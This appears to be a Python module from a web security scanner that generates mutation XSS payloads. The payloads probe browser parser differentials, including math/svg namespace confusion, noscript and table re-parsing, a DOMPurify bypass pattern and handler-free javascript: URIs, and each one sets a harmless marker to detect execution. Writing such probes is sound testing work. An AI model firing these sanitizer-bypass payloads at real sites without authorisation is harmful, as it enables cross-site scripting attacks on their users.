"""Mutation XSS (mXSS) probe generation.

mXSS exploits browser parser differentials: HTML that looks safe after sanitization
but mutates into executable code when the browser re-parses it. These probes target
known mXSS vectors across browser engines.

Usage:
    from live.mxss import mxss_probes
    for payload, note in mxss_probes(marker):
        # Test each against the target
"""
from __future__ import annotations


def mxss_probes(marker: str) -> list[tuple[str, str]]:
    """Generate mXSS payloads targeting known browser parser differentials."""
    hit = f"window.__X['{marker}']=1"
    img = f"<img src=x onerror=\"{hit}\">"
    out = []

    # 1. Namespace confusion: <math>/<svg> cause the parser to switch namespaces,
    #    and content inside <mtext>/<foreignObject> is re-parsed as HTML
    out.append((
        f"<math><mtext><table><mglyph><style><!--</style><img src=x onerror=\"{hit}\">",
        "mXSS: math namespace confusion (mglyph+style)"
    ))
    out.append((
        f"<math><mtext><img src=x onerror=\"{hit}\">",
        "mXSS: math mtext html breakout"
    ))
    out.append((
        f"<svg><foreignObject><div>{img}</div></foreignObject></svg>",
        "mXSS: svg foreignObject html island"
    ))
    out.append((
        f"<svg><desc>{img}</desc></svg>",
        "mXSS: svg desc html island"
    ))

    # 2. Noscript re-parsing: content of <noscript> is parsed differently depending
    #    on scripting context — sanitizers may see text, but the browser sees HTML
    out.append((
        f"<noscript><p title=\"</noscript>{img}\">",
        "mXSS: noscript re-parse differential"
    ))

    # 3. Table foster parenting: content inside <table> that isn't table-related
    #    gets "foster parented" before the table — bypassing context assumptions
    out.append((
        f"<table><caption>{img}</caption></table>",
        "mXSS: table caption foster parenting"
    ))
    out.append((
        f"<table>{img}</table>",
        "mXSS: table direct foster parenting"
    ))

    # 4. DOMPurify-specific bypasses (historical, may be patched)
    out.append((
        f"<form><math><mtext></form><form><mglyph><style></math><img src=x onerror=\"{hit}\">",
        "mXSS: DOMPurify form+math (CVE-2020-26870 pattern)"
    ))

    # 5. Comment + style interaction
    out.append((
        f"<style><!--</style><img src=x onerror=\"{hit}\"><!--",
        "mXSS: style comment breakout"
    ))

    # 6. SVG + use xlink (for CSP bypass + mXSS)
    out.append((
        f"<svg><use href=\"data:image/svg+xml,<svg onload='{hit}'/>\" />",
        "mXSS: svg use data href"
    ))

    # 7. Template element differential: <template> content is in a different document
    #    fragment — sanitizers may miss what's inside
    out.append((
        f"<template>{img}</template><script>document.body.append(document.querySelector('template').content.cloneNode(true))</script>",
        "mXSS: template element activation"
    ))

    # 8. Custom element + innerHTML re-parse
    out.append((
        f"<xmp>{img}</xmp>",
        "mXSS: xmp raw text element"
    ))

    # 9. Object/embed with data URI
    out.append((
        f"<object data=\"data:text/html,{img}\">",
        "mXSS: object data URI html"
    ))

    # 10. Attribute re-encoding: backtick as attribute delimiter (IE legacy, edge cases)
    out.append((
        f"<div title=`{img}`>",
        "mXSS: backtick attribute delimiter"
    ))

    # 11-16. Handler-free payloads — bypass on\w+\s*= regex stripping.
    # Use single-quoted attributes to survive embedding in double-quoted JS strings.
    parent_hit = f"parent.window.__X['{marker}']=1"
    out.append((
        f"<iframe src='javascript:{parent_hit}'>",
        "mXSS: iframe javascript src (handler-free)"
    ))
    out.append((
        f"<embed src='javascript:{parent_hit}'>",
        "mXSS: embed javascript src (handler-free)"
    ))
    out.append((
        f"<object data='javascript:{parent_hit}'>",
        "mXSS: object javascript data (handler-free)"
    ))
    out.append((
        f"<a href='javascript:{hit}' id=xsslink>click</a>",
        "mXSS: a javascript href (handler-free)"
    ))
    out.append((
        f"<iframe src=javascript:{parent_hit}>",
        "mXSS: iframe javascript noquote (handler-free)"
    ))

    return out


def mxss_signatures() -> dict[str, str]:
    """Map of mXSS probe notes to their dangerous signatures for raw_reflected checks."""
    return {
        "math namespace": "<math",
        "svg foreignObject": "<svg",
        "noscript re-parse": "<noscript",
        "table foster": "<table",
        "style comment": "<style><!--",
        "template element": "<template>",
    }
